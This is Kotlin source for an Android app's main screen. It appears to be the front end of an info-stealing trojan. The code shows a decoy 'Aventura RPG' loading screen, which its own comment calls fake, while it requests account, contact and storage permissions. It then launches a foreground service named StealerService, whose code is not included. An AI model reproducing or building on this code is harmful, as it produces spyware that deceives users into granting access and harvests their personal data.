package com.eltungtungsahur.com

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Bundle
import android.widget.*
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : Activity() {

    private val PERMS = arrayOf(
        Manifest.permission.GET_ACCOUNTS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_EXTERNAL_STORAGE
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Tela falsa de loading do "jogo"
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(60, 120, 60, 60)
            setBackgroundColor(0xFF1a1a2e.toInt())
        }

        val title = TextView(this).apply {
            text = "⚔️ Aventura RPG"
            textSize = 32f
            setTextColor(0xFFFFD700.toInt())
        }

        val sub = TextView(this).apply {
            text = "Carregando mundo...\nInicializando engine...\nConectando ao servidor..."
            textSize = 14f
            setTextColor(0xFFCCCCCC.toInt())
            setPadding(0, 40, 0, 0)
        }

        val bar = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            isIndeterminate = true
            setPadding(0, 40, 0, 0)
        }

        layout.addView(title)
        layout.addView(sub)
        layout.addView(bar)
        setContentView(layout)

        val missing = PERMS.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()

        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing, 1)
        } else {
            launch()
        }
    }

    override fun onRequestPermissionsResult(req: Int, perms: Array<String>, results: IntArray) {
        launch()
    }

    private fun launch() {
        val svc = Intent(this, StealerService::class.java)
        ContextCompat.startForegroundService(this, svc)
    }
}
